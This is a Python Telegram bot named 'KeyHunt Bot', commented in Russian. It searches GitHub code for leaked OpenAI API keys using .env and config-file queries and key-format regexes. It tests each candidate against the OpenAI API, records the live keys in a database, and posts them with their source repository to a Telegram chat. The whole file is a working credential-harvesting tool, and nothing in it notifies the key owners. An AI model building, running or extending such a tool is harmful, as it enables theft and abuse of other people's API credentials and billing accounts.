#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import os
import re
import sys
import fcntl
import asyncio
import sqlite3
import time
import requests
from datetime import datetime, timezone
from concurrent.futures import ThreadPoolExecutor
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import ApplicationBuilder, ContextTypes, CommandHandler, CallbackQueryHandler

# --- ЗАЩИТА ОТ ДУБЛИКАТОВ ---
LOCK_FILE = "/tmp/keyhunt_bot.lock"
try:
    _lock_fd = open(LOCK_FILE, "w")
    fcntl.flock(_lock_fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
    _lock_fd.write(str(os.getpid()))
    _lock_fd.flush()
except BlockingIOError:
    print("❌ Бот уже запущен! Выход...")
    sys.exit(0)
except Exception as e:
    print(f"⚠️ Ошибка лока: {e}")

# --- КОНФИГУРАЦИЯ ---
GH_TOKEN = os.environ.get("GITHUB_TOKEN")
TG_TOKEN = os.environ.get("TG_TOKEN")
DB_PATH = "keyhunt.sqlite3"

# Только самые эффективные паттерны
PATTERNS = [
    ("proj", re.compile(r"\bsk-proj-[A-Za-z0-9_\-]{40,250}")),
    ("legacy", re.compile(r"\bsk-[A-Za-z0-9]{40,64}\b")),
    ("svc", re.compile(r"\bsk-svcacct-[A-Za-z0-9_\-]{40,250}")),
    ("admin", re.compile(r"\bsk-admin-[A-Za-z0-9_\-]{40,250}")),
]

# Только ТОП-7 самых эффективных запросов (вместо 19)
QUERIES = [
    '"sk-proj-" in:file',
    '"sk-svcacct-" in:file',
    'filename:.env "OPENAI_API_KEY"',
    'filename:.env.production "OPENAI_API_KEY"',
    'filename:config.json "sk-" "openai"',
    'filename:settings.py "OPENAI_API_KEY"',
    '"OPENAI_API_KEY=sk-" in:file',
]

PLACEHOLDER = re.compile(r"(xxxx|your|example|placeholder|changeme|abcdef123|test|demo|sample)", re.I)

# --- БАЗА ДАННЫХ ---
def init_db():
    conn = sqlite3.connect(DB_PATH)
    conn.execute("""CREATE TABLE IF NOT EXISTS keys (
        key TEXT PRIMARY KEY, kind TEXT, repo TEXT, path TEXT, url TEXT,
        status TEXT, detail TEXT, found_at TEXT
    )""")
    conn.execute("""CREATE TABLE IF NOT EXISTS checked_keys (
        key TEXT PRIMARY KEY, status TEXT, checked_at TEXT
    )""")
    conn.commit()
    return conn

db = init_db()

# --- КЭШ ---
checked_cache = {}
def load_cache():
    try:
        rows = db.execute("SELECT key, status FROM checked_keys").fetchall()
        for key, status in rows:
            checked_cache[key] = status
    except:
        pass
load_cache()

# --- ПРОВЕРКА КЛЮЧА ---
def check_openai_key(key: str):
    if key in checked_cache:
        return checked_cache[key], "Кэш"
    
    headers = {"Authorization": f"Bearer {key}", "Content-Type": "application/json"}
    try:
        r = requests.get("https://api.openai.com/v1/models", headers=headers, timeout=10)
        if r.status_code == 200:
            status = "VALID"
        elif r.status_code == 401:
            status = "DEAD"
        elif r.status_code == 429:
            status = "VALID"
        else:
            status = "UNKNOWN"
    except:
        status = "ERROR"
    
    checked_cache[key] = status
    try:
        db.execute("INSERT OR REPLACE INTO checked_keys VALUES (?,?,?)",
                  (key, status, datetime.now(timezone.utc).isoformat()))
        db.commit()
    except:
        pass
    
    return status, "OK"

# --- ПАРАЛЛЕЛЬНАЯ ПРОВЕРКА КЛЮЧЕЙ ---
executor = ThreadPoolExecutor(max_workers=20)

async def check_key_async(key: str) -> tuple:
    loop = asyncio.get_event_loop()
    return await loop.run_in_executor(executor, check_openai_key, key)

# --- БЫСТРЫЙ ПОИСК ЧЕРЕЗ СНИППЕТЫ GITHUB ---
async def run_scan(context: ContextTypes.DEFAULT_TYPE, chat_id: int):
    test_headers = {"Authorization": f"token {GH_TOKEN}", "Accept": "application/vnd.github.v3+json"}
    
    await context.bot.send_message(chat_id, "⚡ Запускаю БЫСТРЫЙ поиск... (30-60 сек)")
    
    stats = {"snippets": 0, "keys_found": 0, "keys_valid": 0, "keys_dead": 0}
    all_keys_to_check = []
    
    # Собираем все сниппеты со всех запросов
    for i, query in enumerate(QUERIES, 1):
        await context.bot.send_message(chat_id, f"🔍 [{i}/{len(QUERIES)}] {query}")
        
        try:
            r = requests.get(
                "https://api.github.com/search/code",
                params={"q": query, "per_page": 30, "page": 1},  # Только 1 страница!
                headers=test_headers,
                timeout=15
            )
            
            if r.status_code == 403:
                await context.bot.send_message(chat_id, "⏳ Лимит GitHub. Пропускаю...")
                continue
                
            if r.status_code != 200:
                continue
            
            items = r.json().get("items", [])
            
            for item in items:
                # Ищем ключи ПРЯМО В СНИППЕТЕ GitHub (не скачиваем файл!)
                text_matches = item.get("text_matches", [])
                
                for match in text_matches:
                    fragment = match.get("fragment", "")
                    stats["snippets"] += 1
                    
                    for kind, pattern in PATTERNS:
                        for m in pattern.finditer(fragment):
                            key = m.group(0)
                            if PLACEHOLDER.search(key):
                                continue
                            
                            stats["keys_found"] += 1
                            all_keys_to_check.append((key, kind, item))
        
        except Exception as e:
            await context.bot.send_message(chat_id, f"❌ Ошибка: {e}")
        
        # Минимальная пауза между запросами
        await asyncio.sleep(1)
    
    # Параллельная проверка всех найденных ключей
    if all_keys_to_check:
        await context.bot.send_message(chat_id, f"🔑 Найдено {len(all_keys_to_check)} ключей. Проверяю...")
        
        # Проверяем параллельно (по 10 одновременно)
        batch_size = 10
        for batch_start in range(0, len(all_keys_to_check), batch_size):
            batch = all_keys_to_check[batch_start:batch_start + batch_size]
            
            tasks = [check_key_async(key) for key, kind, item in batch]
            results = await asyncio.gather(*tasks)
            
            for (key, kind, item), (status, detail) in zip(batch, results):
                if status == "VALID":
                    stats["keys_valid"] += 1
                    
                    msg = (
                        f"✅ <b>РАБОЧИЙ КЛЮЧ [{kind.upper()}]</b>\n\n"
                        f"<code>{key}</code>\n\n"
                        f"📂 {item['repository']['full_name']}\n"
                        f"📄 {item['path']}\n"
                        f"<a href='{item['html_url']}'>GitHub</a>"
                    )
                    await context.bot.send_message(chat_id, msg, parse_mode="HTML")
                    
                    db.execute("INSERT OR IGNORE INTO keys VALUES (?,?,?,?,?,?,?,?)",
                        (key, kind, item['repository']['full_name'], 
                         item['path'], item['html_url'], status, detail, 
                         datetime.now(timezone.utc).isoformat()))
                    db.commit()
                else:
                    stats["keys_dead"] += 1
    
    # Финальная статистика
    report = (
        f"⚡ <b>Быстрый поиск завершен!</b>\n\n"
        f"📄 Сниппетов: {stats['snippets']}\n"
        f"🔑 Ключей найдено: {stats['keys_found']}\n"
        f"✅ Рабочих: {stats['keys_valid']}\n"
        f"❌ Мертвых: {stats['keys_dead']}\n\n"
        f"⏱ Время: ~{len(QUERIES) + 5} сек"
    )
    await context.bot.send_message(chat_id, report, parse_mode="HTML")

# --- ОБРАБОТЧИКИ ---
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    keyboard = [[InlineKeyboardButton("⚡ Быстрый поиск", callback_data="scan")]]
    await update.message.reply_text(
        "🤖 <b>KeyHunt Bot</b>\n⚡ Быстрый поиск через сниппеты GitHub (30-60 сек):", 
        reply_markup=InlineKeyboardMarkup(keyboard), 
        parse_mode="HTML"
    )

async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    
    if query.data == "scan":
        chat_id = query.message.chat_id
        context.application.create_task(run_scan(context, chat_id))

# --- ЗАПУСК ---
if __name__ == "__main__":
    if not GH_TOKEN or not TG_TOKEN:
        print("❌ Укажите GITHUB_TOKEN и TG_TOKEN!")
        exit(1)
        
    app = ApplicationBuilder().token(TG_TOKEN).build()
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CallbackQueryHandler(button_handler))
    
    port = int(os.environ.get("PORT", 8080))
    
    try:
        import urllib.request, json
        req = urllib.request.Request("http://169.254.169.254/metadata/v1/services/self")
        req.add_header("Metadata-Flavor", "Google")
        with urllib.request.urlopen(req, timeout=3) as resp:
            meta = json.loads(resp.read())
            domain = meta.get("domains", [])[0].get("domain")
    except Exception:
        domain = os.environ.get("RAILWAY_PUBLIC_DOMAIN")
    
    if not domain:
        print("❌ Домен не найден!")
        exit(1)

    url_path = f"/wh_{TG_TOKEN.split(':')[0]}"
    webhook_url = f"https://{domain}{url_path}"
    
    print(f"🌐 Webhook: {webhook_url}")
    print(f"   Порт: {port} | Путь: {url_path}")
    
    app.run_webhook(
        listen="0.0.0.0",
        port=port,
        url_path=url_path,
        webhook_url=webhook_url,
        drop_pending_updates=True,
        allowed_updates=["message", "callback_query"]
    )
